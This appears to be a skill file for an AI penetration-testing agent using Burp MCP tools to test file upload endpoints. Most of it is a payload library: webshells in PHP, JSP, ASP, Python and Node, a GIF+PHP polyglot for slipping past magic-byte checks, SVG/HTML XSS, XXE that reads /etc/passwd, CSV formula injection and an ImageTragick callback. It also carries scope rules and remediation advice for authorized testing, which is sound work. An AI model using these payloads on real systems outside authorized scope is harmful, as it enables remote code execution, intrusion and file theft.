---
skill: malicious-file-upload
name: Malicious File Upload Testing (Orchestrator)
version: 1.0.0
category: file
severity: critical
owasp: [A04:2021]
cwe: [CWE-434]
tags: [vapt, file, upload, malicious, orchestrator]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, upload_endpoint, file_field, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Malicious File Upload (Orchestrator)

## Purpose
Orchestrator for uploading files that do not belong in the target
application — malicious content (webshells, XSS-bearing files, XXE via
SVG/XML, formula-injection CSVs). Dispatches extension/MIME bypass
to `77`/`78`.

## Cross-references
- `77-file-extension-validation-bypass`
- `78-mime-type-validation-bypass`
- `75-unrestricted-file-upload` (parent orchestrator)
- `41-code-injection` (for webshell payload design)
- `10-reflected-xss` / `11-stored-xss` (for SVG/HTML uploads)

## When to Use
- Any file upload endpoint where you suspect malicious files are not
  fully filtered.
- After `75` confirms upload works.
- Any upload where the file is stored server-side and retrievable.

## Preconditions & Signals
- Upload endpoint accepts files.
- Endpoint validates only extension or only MIME (or neither).
- Response reveals whether file was accepted.
- Uploaded file retrievable.

## Agent Workflow

### Phase 0 — Baseline
1. Upload a benign file. Confirm acceptance and retrieval.

### Phase 1 — Bypass classification
2. Upload extension mismatches → detect if extension check is denylist
   or allowlist → dispatch `77`.
3. Upload content mismatches → detect if MIME check is header-only or
   magic-bytes → dispatch `78`.

### Phase 2 — Malicious payload selection
4. **Webshell** (if server executes PHP/JSP/ASP/Python/Ruby):
   - Small server-side code execution proof.
   - Payload depends on stack.
5. **XSS** (if HTML / SVG rendered by browser):
   - SVG with `<script>`, `<svg onload>`, `<foreignObject>`.
   - HTML with `<script>`.
6. **XXE** (if XML / SVG parsed by server):
   - Cross-ref `01-xml-injection` XXE payloads.
7. **CSV / Excel formula injection** (if uploaded CSV processed):
   - `=cmd|' /C calc'!A0`, `=HYPERLINK(...)`.
8. **Image payloads** (if image processed by library):
   - ImageTragick (ImageMagick CVE), EXIF XSS, polyglot.

### Phase 3 — Confirm execution / impact
9. For webshell: fetch uploaded URL with command, check output.
10. For XSS: fetch uploaded URL in headless browser; check for
    `window.__xss`.
11. For XXE: use collaborator OOB.
12. For CSV: check if formula evaluated by downstream tool.

### Phase 4 — Consolidate
13. One finding per root cause (extension check bypass, MIME check
    bypass). Attach proof.
14. Write `findings.json`, `poc/`, `evidence/`.

## Payload Library

**Webshell — PHP**
```php
<?php echo "PROOF:" . shell_exec($_GET['c']); ?>
```
```php
<?php system($_GET['c']); ?>
```
```php
GIF89a<?php system($_GET['c']); ?>
```
(Polyglot — GIF header + PHP. Bypasses magic-byte checks.)

**Webshell — JSP**
```jsp
<%= new java.util.Scanner(Runtime.getRuntime().exec(request.getParameter("c")).getInputStream()).useDelimiter("\\A").next() %>
```

**Webshell — ASP / ASP.NET**
```asp
<% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("c")).StdOut.ReadAll) %>
```

**Webshell — Python**
```python
import os
from flask import Flask, request
app = Flask(__name__)
@app.route("/")
def r(): return os.popen(request.args.get("c","id")).read()
```

**Webshell — Node**
```javascript
require('http').createServer((q,r) => {
  const c = q.url.split('c=')[1] || 'id';
  r.end(require('child_process').execSync(c));
}).listen(8080);
```

**SVG with script — stored XSS**
```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <script type="text/javascript">alert(document.domain)</script>
</svg>
```

**SVG with foreignObject — XSS**
```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <foreignObject>
    <body xmlns="http://www.w3.org/1999/xhtml">
      <script>alert(1)</script>
    </body>
  </foreignObject>
</svg>
```

**SVG with XXE**
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

**HTML with script — stored XSS**
```html
<!DOCTYPE html>
<html><body>
<h1>Uploaded</h1>
<script>alert(document.domain)</script>
</body></html>
```

**HTML with onerror (image broken)**
```html
<img src="x" onerror="alert(1)">
```

**CSV formula injection**
```csv
name,email
=cmd|' /C calc'!A0,"=1+1"
=HYPERLINK("http://COLLAB/","Click me")
```

**Image polyglot — GIF + PHP**
```
GIF89a
<?php system($_GET['c']); ?>
```
(Rename to `.gif` — magic bytes `GIF89a` pass magic check,
PHP interpreter ignores binary prefix.)

**Image polyglot — JPEG + PHP**
```
\xFF\xD8\xFF\xE0 ... (valid JPEG header)
<?php system($_GET['c']); ?>
```

**PDF with JavaScript**
```
%PDF-1.4
...
/OpenAction << /S /JavaScript /JS (app.alert('xss')) >>
...
%%EOF
```

**ImageMagick ImageTragick (CVE-2016-3714)**
```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://COLLAB/payload)'
pop graphic-context
```

**EXIF metadata XSS**
```bash
exiftool -Artist="<script>alert(1)</script>" image.jpg
```

**XLSX with formula**
```
=cmd|' /C calc'!A0
```
(Requires xlsx structure with `xl/worksheets/sheet1.xml` containing
formula cell.)

**DOCX with XXE**
```xml
<!-- word/document.xml -->
<?xml version="1.0"?>
<!DOCTYPE doc [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<w:document>...
```

**ZIP polyglot (if app extracts, see `86-zip-slip`)**
```
Normal zip file with traversal filenames
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Webshell uploaded + executed (output visible) | RCE confirmed |
| SVG/HTML served + executed in browser | Stored XSS confirmed |
| XXE callback from SVG/XML | XXE confirmed |
| CSV formula evaluated | Formula injection confirmed |
| Polyglot passes magic-byte check | Bypass confirmed |
| AV bypass — malicious content stored | Weak content inspection |

## False Positives
- File uploaded but retrieval blocked.
- File retrieved as `Content-Disposition: attachment` — browser
  downloads, doesn't render (SVG still executes if opened locally).
- File stored outside webroot — not web-executable.
- WAF blocks payload — retry with variants.
- Server renames file with new extension.

## Burp MCP Hooks
- `get_proxy_history` for upload flow.
- `set_active_editor_contents` for constructing multipart requests;
  use raw editor to embed binary content (polyglot).
- `send_http1_request` for each variant.
- `send_burp_collaborator` for XXE / external-resource callbacks from
  malicious payloads.
- `get_burp_collaborator_interactions` to confirm.

## Reporting
Endpoint, technique (extension bypass / MIME bypass / content
injection), payload, retrieval path, execution proof, impact
(RCE / stored XSS / XXE), CVSS.

## Remediation
- Extension allowlist (specific).
- Magic-byte validation.
- Rename files (random name, correct extension).
- Serve with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`.
- Serve with `Content-Security-Policy: default-src 'none'; sandbox`.
- AV / sandbox scan on upload.
- Strip EXIF.
- Never execute uploaded files.
- Store outside webroot.
- Patch image libraries (ImageMagick, libvips).
- Patch PDF / office parsers.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Use harmless proof (`id` output / canary / `alert(1)`).
- Never upload real malware.
- Do not leave webshells; clean up immediately.
- Do not execute commands that modify server state.
- Log every request.

## References
- OWASP: "Unrestricted File Upload"
- CWE-434
- ImageTragick (CVE-2016-3714)
- PortSwigger: "File upload vulnerabilities"
- SecLists: upload payloads

## Card

```markdown
---
skill: malicious-file-upload
card: true
full: full/76-malicious-file-upload.md
severity: critical
---
# Malicious File Upload — Card

## Purpose
Orchestrator for uploading malicious content (webshells, XSS-bearing
files, XXE, formula injection).

## Load when
- Upload endpoint confirmed working
- Need to test content-side bypasses beyond extension/MIME

## Signals
- Extension validation present but content not inspected
- Image/PDF/CSV/SVG accepted
- Uploaded file retrievable

## Top payloads
| Type | Payload |
|---|---|
| PHP shell | `<?php system($_GET['c']); ?>` |
| GIF+PHP polyglot | `GIF89a<?php system($_GET['c']); ?>` |
| SVG XSS | `<svg onload=alert(1)>` |
| SVG XXE | `<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]>` |
| HTML XSS | `<html><body><script>alert(1)</script>` |
| CSV formula | `=cmd|' /C calc'!A0` |

## MCP tools
`get_proxy_history`, `send_http1_request` (multipart),
`set_active_editor_contents`, `send_burp_collaborator` (OOB XXE).

## Confirmed when
- Webshell executes (output visible or OOB callback)
- SVG/HTML rendered + JS runs
- XXE callback

## Load full skill for
- Webshell variants per language
- ImageTragick / EXIF / PDF-js specific payloads
- CSV/xlsx formula chains

## Cross-refs
- Extension bypass → `77` · MIME bypass → `78`
- Arbitrary write → `84` · Zip slip → `86`
- XXE → `01`
```